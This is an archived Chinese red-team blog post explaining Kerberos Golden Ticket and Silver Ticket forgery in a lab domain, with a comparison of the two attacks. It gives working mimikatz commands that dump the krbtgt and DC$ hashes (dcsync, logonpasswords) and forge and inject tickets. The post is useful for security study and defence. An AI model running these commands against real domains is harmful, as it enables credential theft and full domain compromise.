---
title: Kerberos协议之黄金票据和白银票据 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/kerberos-golden-ticket-and-silver-ticket
published_at: '2020-11-12'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Kerberos
summary: Golden Ticket 在ASREQ & ASREP中，用户使用自身hash加密时间戳发送给KDC，KDC验证成功后返回用krbtgt hash加密的TGT票据。如果我们有krbtgt的hash，就可以自己给自己签发任意用户的tgt票据。
license: 版权归原作者所有
content_hash: sha256:5b0a8b2c4e700ad28617428aad210070985faf52882e9c0add17b0ddf0ef1518
---

> **原文标题**：Kerberos协议之黄金票据和白银票据 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/kerberos-golden-ticket-and-silver-ticket>
> **发布日期**：2020-11-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Kerberos协议之黄金票据和白银票据

Golden Ticket 在ASREQ & ASREP中，用户使用自身hash加密时间戳发送给KDC，KDC验证成功后返回用krbtgt hash加密的TGT票据。如果我们有krbtgt的hash，就可以自己给自己签发任意用户的tgt票据。

Y4er2020年11月12日2 分钟阅读

[#Kerberos](/tags/Kerberos/)

文章目录

[Golden Ticket](#golden-ticket)[Silver Ticket](#silver-ticket)[两者区别](#两者区别)[参考](#参考)

填坑

## Golden Ticket

在AS_REQ & AS_REP中，用户使用自身hash加密时间戳发送给KDC，KDC验证成功后返回用krbtgt hash加密的TGT票据。如果我们有krbtgt的hash，就可以自己给自己签发任意用户的tgt票据。

制作金票需要先导出来krbtgt的hash

```
lsadump::dcsync /domain:test.local /user:krbtgt
```

然后需要sid和krbtgt的hash，这里生成Golden Ticket不仅可以使用aes256，也可用krbtgt的NTLM hash，可以用mimikatz “lsadump::lsa /patch”导出。

```
kerberos::golden /domain:test.local /sid:S-1-5-21-514356739-3204155868-1239341419 /aes256:b4e2924c2d378eda457c2dd3810fdde0a5312354c2b26bc677dfb48e46a17fe7 /user:administrator /ticket:gold.kirbi
```

![image.png](./images/01.webp)

然后我们使用这张票据就可以随意在某一台机器上ptt访问dc了。

![image.png](./images/02.webp)

## Silver Ticket

白银票据是出现在TGS_REQ & TGS_REP过程中的。在TGS_REP中，不管Client是否有权限访问特殊服务，只要Client发送的TGT票据是正确的，那么就会返回服务hash加密的tgs票据。如果我们有了服务hash，就可以签发tgs票据。

此处使用dc的cifs服务做演示。首先需要获得如下信息：

1. /domain
2. /sid
3. /target:目标服务器的域名全称，此处为域控的全称
4. /service：目标服务器上面的kerberos服务，此处为cifs
5. /rc4：计算机账户的NTLM hash，域控主机的计算机账户
6. /user：要伪造的用户名，此处可用silver测试

`sekurlsa::logonpasswords`导出服务DC$账户的ntlm hash

![image.png](./images/03.png)

```
kerberos::golden /domain:test.local /sid:S-1-5-21-514356739-3204155868-1239341419 /target:dc.test.local /service:cifs /rc4:9150e40e4ec936a15baf384ca382a3df /user:dc$ /ptt
```

![image.png](./images/04.webp)

不仅仅是cifs服务还有其他：

![image.png](./images/05.webp)

ldap可以用来dcsync

## 两者区别

白银票据与黄金票据的不同点

1. 访问权限不同
   Golden Ticket: 伪造 TGT,可以获取任何 Kerberos 服务权限
   Silver Ticket: 伪造 TGS,只能访问指定的服务
2. 加密方式不同
   Golden Ticket 由 krbtgt 的 Hash 加密
   Silver Ticket 由服务账号(通常为计算机账户)Hash 加密
3. 认证流程不同
   Golden Ticket 的利用过程需要访问域控,而 Silver Ticket 不需要

## 参考

1. [域渗透——Pass The Ticket](https://wooyun.js.org/drops/%E5%9F%9F%E6%B8%97%E9%80%8F%E2%80%94%E2%80%94Pass%20The%20Ticket.html)
2. <https://adsecurity.org/?p=2011>
3. <http://sh1yan.top/2019/06/03/Discussion-on-Silver-Bill-and-Gold-Bill/>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Kerberos协议之Kerberoasting和SPN**](/posts/kerberos-kerberoasting-spn/)

[下一篇 →**Kerberos协议之PAC及MS14-068**](/posts/kerberos-pac/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月22日3 分钟阅读

## [Kerberos Bronze Bit Attack 绕过约束委派限制](/posts/kerberos-bronze-bit-attack/)

Kerberos Bronze Bit Attack又称Kerberos青铜比特攻击，由国外netspi安全研究员Jake Karnes发现的漏洞，并且申请了CVE-2020-17049编号。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-bronze-bit-attack/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日3 分钟阅读

## [XXE到域控复现(基于资源的约束委派)](/posts/xxe-to-dc-replay/)

概述 本文主要复现该文章中XXE中继的部分，主要利用的技术为通过XXE实现NTLM中继从而添加基于资源约束委派，最后拿到webdav的TGS票据。

[#Kerberos](/tags/Kerberos/)

[→](/posts/xxe-to-dc-replay/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年12月12日4 分钟阅读

## [Kerberos协议之基于资源的约束委派](/posts/kerberos-resource-based-constrained-delegation/)

在之前的约束委派文章中提到，如果配置受约束的委派，必须拥有SeEnableDelegation特权，该特权是敏感的，通常仅授予域管理员。为了使用户/资源更加独立，Windows Server 2012中引入了基于资源的约束委派。基于资源的约束委派允许资源配置受信任的帐户委派给他们。

[#Kerberos](/tags/Kerberos/)

[→](/posts/kerberos-resource-based-constrained-delegation/)
